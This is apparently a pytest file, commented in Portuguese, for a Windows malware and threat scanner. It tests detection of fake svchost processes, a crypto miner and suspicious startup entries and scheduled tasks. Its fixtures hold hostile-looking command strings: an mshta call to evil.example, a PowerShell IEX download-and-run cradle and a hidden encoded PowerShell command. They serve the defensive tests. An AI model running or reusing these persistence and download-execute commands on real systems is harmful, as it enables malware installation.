"""Testes de precisão para o scanner de segurança e ameaças ocultas."""

from assistente_pc.core.runner import CommandResult
from assistente_pc.core.security import (
    analyze_process_entry,
    analyze_scheduled_task,
    analyze_startup_entry,
    run_security_scan,
)


def test_detects_masquerading_windows_core_process_without_false_positive() -> None:
    legit = analyze_process_entry("svchost.exe", r"C:\Windows\System32\svchost.exe", "", pid=100)
    assert legit is None

    fake = analyze_process_entry("svchost.exe", r"C:\Users\Public\svchost.exe", "", pid=999)
    assert fake is not None
    assert fake.severity == "Alto"
    assert "fora da pasta oficial" in fake.reason.lower()


def test_detects_miner_pup_and_obfuscated_powershell() -> None:
    miner = analyze_process_entry("xmrig.exe", r"C:\Users\Joao\AppData\Roaming\xmrig.exe", "", pid=200)
    assert miner is not None
    assert miner.severity == "Alto"

    pup = analyze_process_entry("WebCompanion.exe", r"C:\Program Files\Lavasoft\WebCompanion.exe", "", pid=201)
    assert pup is not None
    assert pup.severity == "Médio"

    encoded = analyze_process_entry(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell.exe -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        pid=202,
    )
    assert encoded is not None
    assert encoded.severity == "Alto"


def test_detects_temp_process_and_ignores_normal_installed_app() -> None:
    normal = analyze_process_entry(
        "chrome.exe",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        "",
        pid=300,
    )
    assert normal is None

    temp_proc = analyze_process_entry(
        "helper_x.exe",
        r"C:\Users\Maria\AppData\Local\Temp\helper_x.exe",
        "",
        pid=301,
    )
    assert temp_proc is not None
    assert temp_proc.severity == "Médio"


def test_detects_suspicious_startup_and_scheduled_tasks() -> None:
    bad_startup = analyze_startup_entry("WinUpdate", "mshta.exe https://evil.example/payload.hta", hive="HKCU")
    assert bad_startup is not None
    assert bad_startup.severity == "Alto"

    good_startup = analyze_startup_entry("OneDrive", r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe"', hive="HKCU")
    assert good_startup is None

    ms_task = analyze_scheduled_task("Update", r"\Microsoft\Windows\Update", "powershell.exe", "-enc AAAAAAAAAAAAAAAAAAAA")
    assert ms_task is None

    evil_task = analyze_scheduled_task(
        "HiddenSync",
        r"\HiddenSync",
        "powershell.exe",
        "-NoProfile -Command IEX (New-Object Net.WebClient).DownloadString('http://x.y/a')",
    )
    assert evil_task is not None
    assert evil_task.severity == "Alto"


def test_run_security_scan_end_to_end_mocked() -> None:
    def fake_runner(cmd, on_output, timeout):
        script = cmd[-1]
        if "Get-MpComputerStatus" in script:
            return CommandResult(list(cmd), 0, '{"RealTimeProtectionEnabled":false,"AntivirusEnabled":true,"AntivirusSignatureAge":1}', "")
        if "Win32_Process" in script:
            return CommandResult(
                list(cmd),
                0,
                '[{"Name":"xmrig.exe","ProcessId":4444,"ExecutablePath":"C:\\\\Users\\\\Public\\\\xmrig.exe","CommandLine":""}]',
                "",
            )
        if "Get-ScheduledTask" in script:
            return CommandResult(list(cmd), 0, "[]", "")
        return CommandResult(list(cmd), 0, "", "")

    report = run_security_scan(runner=fake_runner)
    assert report.defender.available is True
    assert report.defender.realtime_enabled is False
    assert report.processes_scanned == 1
    assert report.high_count >= 2
